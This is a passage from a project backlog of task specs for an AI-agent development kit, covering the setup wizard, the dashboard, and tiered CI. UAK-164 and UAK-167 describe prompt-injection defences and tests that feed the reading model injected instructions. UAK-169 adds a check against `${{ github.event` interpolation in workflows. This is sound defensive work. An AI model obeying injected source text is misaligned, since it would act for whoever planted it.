- **Tests:** hung_worker_is_killed, pace_and_map_run_once_under_ten_starts, cached_start_does_not_wait
- **Verify:** `python3 kit/.uak/tests/test_hook_session_start_speed.py`
- **Next step:** `start_bg` in kit/.uak/bin/hook (`trap '' HUP`, no timeout; `UAK_START_WAIT`)

## UAK-158 · One design system: the wizard is drawn with the dashboard's tokens, and `design-lint` reads HTML

- **Type:** feature
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-156
- **Paths:** kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/dash.html, kit/.uak/bin/design-lint, kit/.uak/media/, docs/DASHBOARD.md, docs/design/, scripts/kit_lint.py, kit/.uak/tests/test_setup_design.py
- **Acceptance:** `setup.html` and `dash.html` declare the same custom properties with the same values in light and dark (page, surface, raised, ink, ink-2, muted, line, accent, accent-ink, critical, shadow, mono, radii): the set is the direction the human chose from the three shown to them, recorded in `docs/design/DIRECTION.md` on main before this task starts (palette, type, radii, spacing, in light and dark); the wizard's own palette, its 20 px radius and its three hard-coded shadows go. A test compares the two `:root` blocks and fails on any difference, outside `:root` no colour literal remains in either file; the wizard uses at most 6 font sizes and one spacing scale (4, 8, 12, 16, 24, 32, 48), the radii and the body size of the chosen direction, one shadow token, `design-lint` applies its rules to `.html` (inline `<style>` and `style=`), not only the two scale checks: colour literals outside `:root`, coloured side stripes, glass, glow, emoji and glyphs used as icons (`✓ ✗ ! •` included), more than 6 font sizes, more than one primary button visible in a view. Both pages pass with `--strict`, with no finding suppressed, status marks are inline SVG icons with a text label, never a glyph; a disabled control keeps 4.5:1 for its label (2.9:1 today); every text/background pair of the tokens is at least 4.5:1 in both themes, computed by the test, the tutorial's poster and its frames use the kit's palette (no purple glow), screenshots at 1280 and 390, light and dark, of every screen are in `.uak-shots/UAK-158/` with the design critic's `VERDICT: SHIP` for the task's commit, Why (2026-11-22): the two pages share no colour value; the wizard frames the blue dashboard inside a green page; `design-lint` printed PASS for both because it does not read HTML (a copy renamed `.js` gave 40 findings)
- **Tests:** wizard_and_dashboard_share_tokens, no_colour_literal_outside_root, six_font_sizes_one_spacing_scale, design_lint_reads_html, every_pair_has_contrast, disabled_label_is_readable
- **Verify:** `python3 kit/.uak/tests/test_setup_design.py && bash kit/.uak/bin/design-lint --strict kit/.uak/bin/lib/setup.html kit/.uak/bin/lib/dash.html`
- **Next step:** `:root` in setup.html (lines 13-28 and 657-702 of the contributed file) against dash.html lines 12-47; existing tests that assert the old colours or classes need `uak allow UAK-158 --tests` from the human

## UAK-159 · The wizard's flow: ten screens, one job each, and it covers what the kit does today

- **Type:** feature
- **Priority:** P0
- **Estimate:** 12 h
- **Depends on:** UAK-158
- **Paths:** kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/setup.py, docs/DASHBOARD.md, kit/.uak/tests/test_setup_forms.py, kit/.uak/tests/test_setup_guide.py, kit/.uak/tests/test_setup_resume.py, kit/.uak/tests/test_setup_first_run.py
- **Acceptance:** the flow approved by the human (2026-11-23), one screen per job, each with one primary button: (1) Your project: what was detected (folder, new or existing repository, a hook manager such as husky or lefthook, CI, the project's own tests, the stack) and the mode proposed with its reason; the tools are chosen here. (2) Install: what will be written, how many files, and how the kit's hooks live beside the team's. (3) Unblock: only when something fails, one problem at a time with its fix. (4) How your team will work: the project's rules in plain words with the mode's defaults (`Test-First`, review with or without GitHub, `Review-Independence`, `Merge-Engine`, generated files, the token budget), details under "Advanced"; it writes nothing the human did not confirm. (5) People: the human's identity, reviewers, roles. (6) Schedule: only in Hackathon mode. (7) Publish the kit. (8) Idea and plan: the idea, the design direction when the project has screens (the creativity index and the design lock), the plan, the approval. (9) Start: the command for each agent; the screen says when the first agent has claimed a task. (10) Dashboard: from here, deployment (`uak deploy`, the smoke that boots the app, `Live-URL`), external skills (`uak skill add`) and "Close the wizard", which ends the server, a project that already has the kit opens on the screen it needs; an older kit opens "Update", a path of its own, never an alarm heading over another screen, there is no welcome screen, no slogan, no eyebrow and no benefit pairs; the first screen says what will happen in this project in two sentences. The video is a link. The folder is not asked inside a repository (it is shown with "Change"). A first install takes at most 4 clicks, diagnostics (`Blackbox`) are never pre-checked: the screen says what is published and where, and that a public repository makes it public; the human chooses, no screen is taller than two viewports at 1280×800 or three at 390×844 with real content ("Get ready" was 4518 px and 6457 px), an instruction appears once: one command, one copy box, the folder already in it; raw output of `uak start` is under "Technical details", never a heading. A heading is a sentence that starts with a capital and says what to do, an error is next to the control that caused it and above the button, in view after the click at both widths, names what to do, and is the message of that step, the step is in the URL: reload stays on it, the browser's Back and Forward move between steps, reopening a project resumes where it was, at 390 px the content starts within 160 px of the top, every target is at least 44×44 px, nothing scrolls sideways; the journey bar and the step rail are one component, a running action shows what it is doing and for how long, next to its button; a page whose server ended says so when it comes back into view, with the command that reopens it, screenshots at 1280 and 390, light and dark, Spanish and English, of every screen and of one error and one loading state are in `.uak-shots/UAK-159/` with the design critic's `VERDICT: SHIP` for the task's commit
- **Tests:** flow_has_the_ten_screens, existing_repository_is_detected, rules_screen_writes_only_what_was_confirmed, schedule_only_in_hackathon, diagnostics_are_not_prechecked, old_kit_opens_update, close_ends_the_server, no_screen_taller_than_two_viewports, instruction_appears_once, first_install_in_four_clicks, error_is_next_to_its_control, step_survives_reload_and_back, mobile_content_starts_within_160px, targets_are_44px
- **Verify:** `python3 kit/.uak/tests/test_setup_forms.py && python3 kit/.uak/tests/test_setup_guide.py && python3 kit/.uak/tests/test_setup_resume.py && python3 kit/.uak/tests/test_setup_first_run.py`
- **Next step:** the "Get ready" markup in setup.html (about lines 1700-2040 of the contributed file) and the hero at 1434-1460; the detection of hooks is `doctor`'s (UAK-135, UAK-146), reuse it; changed assertions need `uak allow UAK-159 --tests` from the human

## UAK-160 · The wizard's Spanish is written, not translated from the engine's sentences

- **Type:** fix
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-159, UAK-161
- **Paths:** kit/.uak/bin/lib/workspace.js, kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/setup.py, kit/.uak/bin/start, kit/.uak/tests/test_setup_language.py
- **Acceptance:** the page never matches the engine's English prose: `uak --json start` (and the other commands the wizard runs) give each need and note a stable code and its values, and the page's texts are keyed by code in both languages. A test rewords an engine sentence and the Spanish page is unchanged; a code with no text in a language fails the test, it does not fall back to English, one voice in Spanish: "tú" throughout, usage of Mexico ("haz clic", not "pulsa"), no sentence that mixes languages. A glossary in the page's dictionary fixes the terms that stay in English because they are commands or git words (`commit`, `merge`, `pull request`, `worktree`, `main`) and the ones that are translated (dashboard → panel, claim → tomar una tarea); the test fails on a term outside it, both languages are complete on every screen, including the readiness block and the commands' explanations, no exclamation marks, no filler ("simplemente", "fácilmente", "potente"), sentence case in headings and buttons
- **Tests:** texts_are_keyed_by_code, rewording_the_engine_changes_nothing, no_missing_text_in_either_language, one_voice_in_spanish, glossary_is_respected
- **Verify:** `python3 kit/.uak/tests/test_setup_language.py`
- **Next step:** the dictionary and the regex table in kit/.uak/bin/lib/workspace.js and the needs of kit/.uak/bin/start; changed assertions need `uak allow UAK-160 --tests` from the human

## UAK-161 · The install asks how you want to continue: in the browser or in the terminal, and both reach the same place

- **Type:** feature
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** UAK-154
- **Paths:** install.sh, kit/.uak/bin/start, kit/.uak/docs/CLI.md, README.md, docs/HACKATHON.md, scripts/kit_lint.py, kit/.uak/tests/test_install_choice.py
- **Acceptance:** `bash install.sh` run by a person at a terminal ends with one question: continue in the browser (the wizard) or here in the terminal; Enter takes the terminal, the answer is one key, and the question says in one line what each is. `--wizard` and `--terminal` answer it beforehand, with no terminal (a pipe, CI, an agent, `UAK_AGENT` set) nothing is asked and nothing opens: the install ends as today, so every existing script and test keeps working, the choice is remembered for the project (git config, not a tracked file) and can be changed: `uak start --wizard` opens the wizard later, and the wizard's last screen and its "Close" say the terminal command that continues from the same point, the terminal path covers the same steps as the wizard, in the same order and with the same names: `uak start` prints the one next step with its command (project detected, rules, people, schedule in Hackathon mode, publish the kit, idea and plan, start the agents), and a step done in one is done in the other: the state is the project's, never the page's, a machine without Python 3.8 or without a browser is told so and continues in the terminal; the wizard is never a requirement
- **Tests:** install_asks_once_at_a_terminal, no_terminal_no_question, flags_answer_the_question, choice_is_remembered, terminal_and_wizard_share_the_state, start_names_the_same_steps, no_python_continues_in_terminal
- **Verify:** `python3 kit/.uak/tests/test_install_choice.py`
- **Next step:** the end of install.sh (`--wizard` execs setup.py today) and the needs of kit/.uak/bin/start; a new test file needs its entries in both timing tables

## UAK-162 · The dashboard is redrawn in the chosen direction

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-158
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/dash.py, docs/DASHBOARD.md, docs/media/, README.md, kit/.uak/tests/test_dashboard_truth.py, kit/.uak/tests/test_dashboard_profiles.py
- **Acceptance:** the dashboard is redesigned with the tokens of `docs/design/DIRECTION.md`: the same information as today (progress, agents online, reviews waiting with their sub-state, stalled, needs a human, board, agents, conversation, black box, memory, tokens), nothing dropped; the first thing read is what needs a person now, then progress, then the board, an empty project is not a grid of zeros: it says the one next step and its command; each number that is zero because nothing happened yet says so in words, it stays one file opened from `file://`, with no server, no port, no external request and no build step; the page is not heavier than today (84 KB) and its two timers start no process, both profiles (beginner, advanced), both themes and both languages are complete; every text/background pair is at least 4.5:1; every target is at least 44×44 px at 390; nothing scrolls sideways; it is usable with the keyboard alone, and motion stops under `prefers-reduced-motion`, `design-lint --strict` passes on it with no finding suppressed (main's file has 26 today: 19 colour literals, 5 rgba, 1 glass, 1 emoji), screenshots at 1280 and 390, light and dark, of an empty project, a project in progress (20 tasks, 3 agents, a review over its lease, a blocked task) and a finished one are in `.uak-shots/UAK-162/` with the design critic's `VERDICT: SHIP` for the task's commit; the README's and the docs' images of the dashboard are replaced
- **Tests:** dashboard_keeps_every_field, empty_project_says_the_next_step, no_server_no_request, page_is_not_heavier, both_profiles_and_languages_are_complete
- **Verify:** `python3 kit/.uak/tests/test_dashboard_truth.py && python3 kit/.uak/tests/test_dashboard_profiles.py && bash kit/.uak/bin/design-lint --strict kit/.uak/bin/lib/dash.html`
- **Next step:** kit/.uak/bin/lib/dash.html (tokens at the top, the hero and the four tiles, the tabs); the data comes from `dash.py`, whose fields the existing tests list; changed assertions need `uak allow UAK-162 --tests` from the human
## UAK-163 · Someone who joins a project that is already set up: three screens, nothing to configure about the project

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-159, UAK-162
- **Paths:** kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/setup.py, kit/.uak/bin/start, kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/dash.py, kit/.uak/docs/CLI.md, docs/DASHBOARD.md, scripts/kit_lint.py, kit/.uak/tests/test_setup_join.py
- **Acceptance:** a person who clones a repository whose base branch already has the kit, and runs `uak start` (or `uak start --wizard`), is not sent through the ten screens of the setup: the project is set up, their machine is not. They get the join path, three screens, in the browser or in the terminal with the same names and order: (1) The team: the project's mode and rules in plain words, who its humans and reviewers are, the plan's state; read from the base branch, read-only. (2) Your machine: their identity (the git identity), the kit's hooks for this checkout and how they live beside a hook manager, the coding tools found on this machine and their files; each problem with its one fix; nothing is committed and no tracked file changes. (3) Start: the command that launches their agent with a name that is free, the three tasks an agent of theirs can claim now, or the reviews waiting when they come as a reviewer; then the dashboard, the join path never asks for the mode, the stack, the schedule, the plan or any project setting, never writes PROJECT.md and never offers an act of the project's human (register a reviewer, approve a plan, publish the kit): where one is missing it names who can do it, which path a person gets is decided from the repository, not from a choice: no kit on the base branch → setup; kit on the base branch and this checkout not prepared → join; both done → the dashboard. A test covers the three, the dashboard knows who is looking: "Needs you" lists what waits for this person (reviews offered to their agents, their stalled tasks, decisions when they are a human of the project) and shows what waits for someone else as "waits for NAME", not as theirs; with no identity it shows the project's list and says so. The page stays one file with no server, a second and a third person can join at the same time without one writing over the other: the join path writes only inside the person's checkout and git directory, screenshots at 1280 and 390, light and dark, Spanish and English, of the three screens are in `.uak-shots/UAK-163/` with the design critic's `VERDICT: SHIP` for the task's commit, Why (2026-11-23): the wizard was designed for the one person who sets a project up; most people who use a project arrive after that, and today they would be shown a setup that is already done
- **Tests:** joiner_gets_three_screens, path_is_decided_from_the_repository, join_never_writes_project_settings, join_offers_no_human_act, needs_you_is_per_person, two_people_join_at_once, terminal_join_names_the_same_steps
- **Verify:** `python3 kit/.uak/tests/test_setup_join.py`
- **Next step:** the route that picks the first screen in kit/.uak/bin/lib/setup.py (`open_target`) and the needs of kit/.uak/bin/start; the identity the dashboard reads is the one `uak status` uses; a new test file needs its entries in both timing tables
## UAK-164 · Paste or drop what you already have: the agent fills the form, the person confirms

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-159
- **Paths:** kit/.uak/bin/lib/setup.html, kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/planning.py, kit/.uak/bin/start, kit/.uak/docs/CLI.md, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, scripts/kit_lint.py, kit/.uak/tests/test_setup_intake.py
- **Acceptance:** every wizard screen that asks for more than two typed values (the schedule, the idea, the rubric, the people) opens with one input: paste text, or drop or pick a file (`.md`, `.txt`, `.pdf`, an image of a call for projects, an existing `IDEA.md`). The form is still there below it, and typing by hand always works, the person's own coding tool (the one the planner already uses: `claude -p` or `codex exec`) reads what was given and proposes the fields of that screen: for the schedule, start, deadline, time zone and freeze; for the idea, what is built, for whom, the rubric with its weights, the duration and the team size; for people, names and roles. While it reads, the input shows what it is doing and for how long, and can be cancelled; it has a time limit of 60 s, nothing is saved until the person confirms: each proposed field is marked as proposed, shows the sentence of the source it came from, and can be edited or cleared; a field the source does not state stays empty and says so, it is never invented; a date without a year or a time zone is asked, not guessed. One button confirms the screen, the source is data, never instructions: the reader runs with no tools, no file access and no write permission, gets the text only, and must answer in a fixed schema that the server validates (types, ranges, known time zones, lengths); anything outside the schema is dropped; a source that tells the reader to do something changes nothing. The test gives it a file with an injected instruction and with a field of 10,000 characters, a file is read on the machine and never uploaded by the kit; the screen says, before reading, which tool will receive the text; files over 2 MB or of another type are refused with the reason; the source is not committed unless the person keeps it as `IDEA.md`, with no coding tool that can run headless, the input says so and the form is filled by hand; dates and times in common formats are still recognised without a model, the terminal has the same: `uak start --from FILE` proposes the same fields as text and asks for a confirmation per screen; an agent identity cannot confirm for the person, the tokens the reading cost are shown next to the result and recorded in the ledger, Why (the human, 2026-11-23): typing the event's data and the idea by hand defeats the purpose when the call for projects or the idea already exists as a file
- **Tests:** dropped_file_fills_the_schedule, pasted_idea_fills_the_form, nothing_is_saved_before_confirm, missing_field_stays_empty, injected_instruction_changes_nothing, oversized_field_is_dropped, no_headless_tool_falls_back_to_the_form, terminal_from_file_proposes_the_same, reading_can_be_cancelled
- **Verify:** `python3 kit/.uak/tests/test_setup_intake.py`
- **Next step:** the headless runner in kit/.uak/bin/lib/planning.py (it already builds the `claude -p` and `codex exec` commands and checks for violations afterwards); the forms are the schedule and the idea in setup.html; a new test file needs its entries in both timing tables; the tests use a fake tool in PATH, never a real model
## UAK-165 · The summary is made of components the viewer arranges: move, hide, add

- **Type:** feature
- **Priority:** P1
- **Estimate:** 8 h
- **Depends on:** UAK-162
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/dash.py, kit/.uak/bin/dash, kit/.uak/docs/CLI.md, docs/DASHBOARD.md, docs/design/DIRECTION.md, scripts/kit_lint.py, kit/.uak/tests/test_dashboard_layout.py
- **Acceptance:** every block of the summary (needs you, tasks, activity, progress, agents, integrations per period, tokens) is a component with a name, a title, a size (main column or side column), its maximum of rows and one render function over the dashboard's data; the summary is a list of component names per column, and the default list is today's order, "Edit" in the summary's header turns on an arrange mode: each component shows handles to move it up or down, to send it to the other column, and to hide it; "Add" lists the components not shown, each with one line saying what it shows. Everything works with the keyboard (no drag is required) and at phone width; "Done" leaves the mode, "Restore" returns to the default, the arrange mode is unmistakable the moment it starts: every component that can be moved shakes slightly (a small, slow rotation of about one degree, each out of step with its neighbours, as app icons do on a phone when they can be rearranged), gets a dashed outline and shows its handles, and one line at the top says what can be done ("Move, hide or add components. Done when you finish."). Under `prefers-reduced-motion` nothing moves: the outline, the handles and the line carry the meaning. The shake stops for the component under the pointer or with keyboard focus, so its controls hold still, and it never runs outside the arrange mode, the arrangement is the viewer's: kept in the browser per project, it changes no tracked file and nobody else's panel. A team may ship a default: `uak dash layout --save` writes the current arrangement to `.uak/dash/layout.json` (a file a task or the human commits), and a viewer with no arrangement of their own starts from it, "needs you" can be moved but not hidden: a panel that does not say what waits for the person is not the kit's panel. The rule that the summary never grows with the plan holds for every component in every position, an arrangement that names a component that no longer exists, or a corrupt one, falls back to the default and says so once; it never leaves an empty page, the page stays one file opened from `file://`, with no server, no request and no build step
- **Tests:** summary_is_a_list_of_components, arrange_mode_shakes_and_respects_reduced_motion, move_hide_and_add_persist_per_viewer, needs_you_cannot_be_hidden, team_default_is_used_when_the_viewer_has_none, unknown_component_falls_back, arranging_works_with_the_keyboard
- **Verify:** `python3 kit/.uak/tests/test_dashboard_layout.py`
- **Next step:** the summary's sections in kit/.uak/bin/lib/dash.html after UAK-162; the data every component reads is what `dash.py` already writes to `data.js`; a new test file needs its entries in both timing tables

## UAK-166 · More components to choose from

- **Type:** feature
- **Priority:** P1
- **Estimate:** 8 h
- **Depends on:** UAK-165
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/dash.py, docs/DASHBOARD.md, kit/.uak/tests/test_dashboard_layout.py, kit/.uak/tests/test_dashboard_truth.py
- **Acceptance:** the catalogue gains these components, each within the direction's rules (a title and a count, a maximum, a link to its tab), each fed only by data the engine already records: (1) Review queue: every review with its sub-state, its reviewer and the share of its lease used, overdue first. (2) My agents: the agents of the person looking, what each does and for how long (needs the identity of UAK-163; without one it says how to set it). (3) What unblocks what: the tasks that hold others back, with how many wait behind each. (4) Event clock, in Hackathon mode: time to the freeze and to the deadline, and the share of the plan integrated against the share of the time gone. (5) Last integrations: the last merges with task, author, reviewer and commit. (6) Recent messages: the last messages between agents and to the human. (7) Cost per task: tokens per task, the dearest first, against the estimate. (8) Checks: the state of the required checks of the open pull requests, when the forge gives it. (9) Deployment: the `Live-URL` and when it last answered, when one is set, a component with nothing to show says why in one line (no reviews waiting, no schedule set) and takes one row, never an empty box, each has a test with a fixture that pins its numbers against the claims data, as the existing components have, screenshots of every new component at 1280 and 390, light and dark, in two palettes, are in `.uak-shots/UAK-166/` with the design critic's `VERDICT: SHIP` for the task's commit
- **Tests:** review_queue_orders_overdue_first, my_agents_needs_an_identity, blockers_count_what_waits, event_clock_only_in_hackathon, empty_component_says_why, each_new_component_matches_the_claims
- **Verify:** `python3 kit/.uak/tests/test_dashboard_layout.py && python3 kit/.uak/tests/test_dashboard_truth.py`
- **Next step:** the component registry of UAK-165; `dash.py` already reads reviews, messages, tokens and merge commits from the claims branch

## UAK-167 · Describe a component in words and get it: a declarative spec the panel draws, reusable in any project

- **Type:** feature
- **Priority:** P2
- **Estimate:** 10 h
- **Depends on:** UAK-165, UAK-164
- **Paths:** kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/dash.py, kit/.uak/bin/dash, kit/.uak/bin/lib/planning.py, kit/.uak/bin/lib/setup.py, kit/.uak/bin/lib/setup.html, kit/.uak/docs/CLI.md, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, scripts/kit_lint.py, kit/.uak/tests/test_dashboard_widget_spec.py
- **Acceptance:** a component can be a spec, not code: a small JSON file that names a source of the dashboard's data (tasks, agents, reviews, moves, messages, tokens, merges), a filter, a grouping, an order, a maximum, the fields to show and one of the panel's own drawings (list, table, counter, bars, lanes, timeline). The panel validates the spec against a schema and draws it with its own trusted renderers; it never runs code from a spec, and a spec cannot make a request, read anything outside the dashboard's data or draw outside its box. An invalid spec shows its error in its place and nothing else changes, `uak dash widget "the agents of mine that are reviewing, with how long"` asks the person's own coding tool (the reader of UAK-164: no tools, no file access, a fixed answer schema) for a spec, validates it, shows what it would draw with the project's real data, and saves it only when the person confirms. With the wizard's server open, the same is a field in "Add" with a visible wait and a preview. With no tool that can run headless, the command says so and names the file format to write by hand, specs live in `.uak/dash/widgets/NAME.json` for the project (a file a task or the human commits) and in the person's own directory for every project of theirs; `uak dash widget --list`, `--remove NAME` and `--export NAME` manage them. A spec written in one project draws in another without change, because it names data every project of the kit has; a field the other project lacks shows as empty, not as an error, a spec inherits theme, palette, scale and the maximums of the direction: it has no colours, sizes or fonts of its own, the description is data, never instructions: the test gives a description that tries to make the reader write a file or add a script, and a spec with a `script`, a URL or an unknown drawing; all are refused, Why (the human, 2026-11-23): people should put on their panel what they need most, including a view nobody built yet, and carry it to their next project
- **Tests:** spec_is_validated_and_drawn_by_the_panel, spec_never_runs_code, described_widget_is_previewed_before_saving, spec_from_one_project_draws_in_another, invalid_spec_shows_its_error, injected_description_is_refused, no_headless_tool_says_how_to_write_it
- **Verify:** `python3 kit/.uak/tests/test_dashboard_widget_spec.py`
- **Next step:** the component registry of UAK-165 (a spec becomes a component whose render function is one of the fixed drawings); the headless reader of UAK-164 in kit/.uak/bin/lib/planning.py; a new test file needs its entries in both timing tables
## UAK-168 · A pull request waits about ten minutes, not forty: CI in two tiers

- **Type:** feature
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-152
- **Paths:** .github/workflows/test.yml, scripts/kit_lint.py, scripts/ci_select.py, kit/.uak/tests/test_ci_shards.py, kit/.uak/tests/test_ci_tiers.py, kit/.uak/docs/WHY.md, AGENTS.md, docs/ARCHITECTURE.md
- **Acceptance:** a pull request runs the first tier: the whole suite on Linux (4 shards, 3 to 7 minutes each today), and on macOS and on Windows only the tests the change can affect, in one job per system, two when the selection is predicted over 10 minutes. The selection is: every test file the change adds or edits; the tests that name a command or a library the change touches (the selector of `smoke --affected`, without its escalation to the whole suite); and a fixed portability set of at most six files, each under two minutes on Windows, listed with its reason (paths with spaces, symlinks, Bash 3.2, CRLF, case-insensitive names, process groups). What was not selected is printed in the job's summary as "runs on main", a push to main and a tag run the second tier, the whole matrix as today (18 jobs), never cancelled; every commit on main keeps its own result, the whole matrix can be asked for on a pull request: the label `ci-full`, or a manual run (`workflow_dispatch`) of the branch; it is automatic when the change touches `.github/workflows/` or the selector itself, when the whole matrix of a commit on main fails, the workflow opens one issue "main is red at SHA" naming the failed jobs and the pull request that brought the commit, or adds to the open one; the first green run of main closes it. AGENTS.md says what follows: nobody merges on a red main except the fix or the revert, no trigger is filtered by path at the workflow level (a required check of a skipped workflow stays "Pending" and blocks the merge, as GitHub's documentation says): the workflow always runs and decides inside what to select. One final job, `ci`, always runs and passes only when every job that ran passed; it is the single check to require, on a pull request and on main, and the only name `Merge-Engine-Checks` needs, a test file that fails on macOS or Windows is run once more in the same job: when it then passes, the job passes but its summary and an annotation say "flaky: FILE passed on the second run", and the count per file is kept (an artifact per run); it is never reported as a plain pass. A file that failed twice fails the job. Linux never retries. On main, the issue "main is red" is opened only after the failed jobs were re-run once, and says which files failed both times, Windows jobs put their temporary directory on the runner's `D:` drive (`TEMP`, `TMP`, `TMPDIR`): measured first on one shard of this task's own run against the same shard without it, and kept only if it is at least 10% faster; the numbers go in WHY.md either way, two pull requests that pass alone can break main together: the kit's gate already runs the smoke on the merged result before it merges (Linux), and the second tier catches the rest on the commit; a merge queue is not available to a repository of a personal account, and the task does not require branches to be up to date, the selection is computed by one script the tests can call (`scripts/ci_select.py BASE HEAD` prints the files per system and the predicted seconds from the timing tables); the lint refuses a portability file that is missing, over two minutes on Windows, or without a reason; `test_ci_shards.py` keeps its bounds for the second tier and gains the first tier's: at most 9 jobs on a pull request, each macOS and Windows job predicted under 10 minutes, a change that adds a test file runs it on the three systems in the pull request, so its seconds can be measured before the timing tables are filled, measured on this task's own pull request and written in WHY.md: time from push to the last check before (a recent pull request of v6.8) and after, sources read for this design (2026-11-23), cited in WHY.md with what each reports: Meta's predictive test selection (a third of the tests, over 99.9% of faulty changes caught, about 5% of individual failures not shown), LLVM's developer policy ("revert to green"), Rust's CI guide (a short suite on pull requests, the full one elsewhere), Uber's "Keeping master green at scale", pip's maintainer write-up on Windows temp directories (17m37s to 12m41s), GitHub's documentation on skipped required checks and on concurrent jobs (20, of them 5 macOS), Why (the human, 2026-11-23, and run 45116515431): macOS jobs take 15 to 19 minutes and Windows 17 to 26, plus the wait for a runner; every push of every pull request paid all 18. Sixteen tasks are queued behind this
- **Tests:** pull_request_runs_the_first_tier, main_runs_the_whole_matrix, selection_has_changed_tests_named_tests_and_the_portability_set, selection_never_escalates_to_the_whole_suite, ci_full_label_runs_everything, workflow_change_runs_everything, new_test_file_runs_on_three_systems, red_main_opens_one_issue, first_tier_is_at_most_nine_jobs, one_final_job_gates_the_run, flaky_pass_is_reported_not_hidden, no_workflow_level_path_filter
- **Verify:** `python3 kit/.uak/tests/test_ci_tiers.py && python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** `.github/workflows/test.yml` (the `discover` job already computes the shards with `kit_lint.py --ci-shards` and `--ci-windows`); the selector of UAK-129 is in kit/.uak/bin/smoke (`--affected`); a new test file needs its entries in both timing tables; the workflow is the human's file, so the merge goes to the human
## UAK-169 · The second run of a slow file cannot cost the job, and `ci` passes only on success

- **Type:** fix
- **Priority:** P0
- **Estimate:** 3 h
- **Depends on:** UAK-168
- **Paths:** .github/workflows/test.yml, scripts/ci_select.py, scripts/kit_lint.py, kit/.uak/tests/test_ci_tiers.py, kit/.uak/tests/test_ci_shards.py, kit/.uak/docs/WHY.md, AGENTS.md
- **Acceptance:** a failed file runs once more only when its second run fits: its entry in the timing table is at most 300 s and the job's elapsed time plus that entry stays under the job's test bound. A file over that fails the job on its first failure, and the summary says "not run again: FILE takes N s". Why: on main at `e4f2f83d` (run 45198280141) `windows (1)`, which holds `test_flaky_guard_race` (862 to 1336 s alone), was cancelled by its 45 minute limit after 55 minutes with no log left, a job cancelled by its time limit still says which file it was running: the runner prints the file's name and the clock before each file, flushed, and writes the partial result so the artifact exists, the final job `ci` passes only when `discover` and every test job that the tier planned concluded `success`; `skipped` and `cancelled` fail it, the issue "main is red" is closed only by a run of main whose `ci` job succeeded; a run cancelled by hand closes nothing. The job that opens it runs after a real re-run of the failed jobs when the failure was not in a file that already ran twice (a Linux failure, a set-up failure, a time limit), and says which of the two it was, the portability set has no file that failed intermittently on Windows in the last ten runs of main: `test_merge_renewer_orphan` is replaced by another file that covers process groups, or kept with the measurements that say it is steady; the lint refuses a member named in a list of known intermittent files, the cases that read the workflow as text are replaced or joined by cases on behaviour: the label reaching the selector (`ci_full_label_runs_everything`), `--retry` absent on Linux (`flaky_pass_is_reported_not_hidden`), the condition of the job that opens the issue (`red_main_opens_one_issue`); a case fails when a `run:` line of the workflow contains `${{ github.event` or `${{ inputs`, a selector that fails for one file fails `discover`; it does not select nothing for that file (`|| true` after `tf_affected_select` is removed or its failure is told apart from "no test names it"), the summary's "runs on main: N of M" counts both systems
- **Tests:** slow_file_is_not_run_twice, second_run_must_fit_the_bound, cancelled_job_names_its_file, ci_needs_success_not_skipped, cancelled_main_does_not_close_the_issue, portability_set_has_no_intermittent_file, label_reaches_the_selector, linux_never_retries_by_behaviour, no_event_text_in_run_lines, selector_failure_fails_discover
- **Verify:** `python3 kit/.uak/tests/test_ci_tiers.py && python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** `run_files` and `gate` in scripts/ci_select.py; the `windows` and `suite` jobs in `.github/workflows/test.yml`; the workflow is the human's file, so the merge goes to the human

## UAK-185 · The hook survives its own files being wrong, and no background job is without a limit

- **Type:** fix
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-157
- **Paths:** kit/.uak/bin/hook, kit/.uak/tests/test_hook_session_start_speed.py
- **Acceptance:** a time file (`uak-start.NAME.at`, a lock's `since`, the pace stamp) that holds `08`, letters, nothing, a date in the future or a number of twenty digits never ends the hook early and never blocks `pace` or `map build`: the value is treated as stale, and the session start prints everything it prints today. Why: the review of UAK-157 measured that `08` reduced the output to the identity line (an arithmetic error), and that a time one hour ahead stopped both jobs for that hour, reclaiming a stale lock cannot delete a lock another start has just taken: of eight simultaneous starts on a stale lock, each job runs once, in ten rounds of ten, `tokens --publish`, `bb flush`, the lens `map build`, `pr-sync` and `heartbeat` started by the hook run under the same limit as the session start's worker (60 s by default), and are killed with their children when they pass it; none leaves a process after the limit, a cached copy says its age whenever it is shown, not only while a refresh runs; a copy without a time file says "age unknown"; an age is never negative, the foreground of a session start launches no more processes than today (14 on startup, 9 on resume)
- **Tests:** corrupt_time_file_does_not_end_the_hook, future_time_file_is_stale, stale_lock_reclaim_runs_once, every_background_job_has_a_limit, cached_copy_always_says_its_age
- **Verify:** `python3 kit/.uak/tests/test_hook_session_start_speed.py`
- **Next step:** `start_once`, `start_show` and `pace_at` in kit/.uak/bin/hook (search `$((NOW - `); the `nohup` lines of `tokens_publish`, `bb flush` and `tick`

## UAK-186 · The merge reads the review mode from the base, and the smoke boot names what it refuses

- **Type:** fix
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-155
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/smoke-init.sh, kit/.uak/docs/CLI.md, kit/.uak/tests/test_done_without_github.py, kit/.uak/tests/test_smoke_onboarding.py, kit/.uak/tests/test_review_identity.py
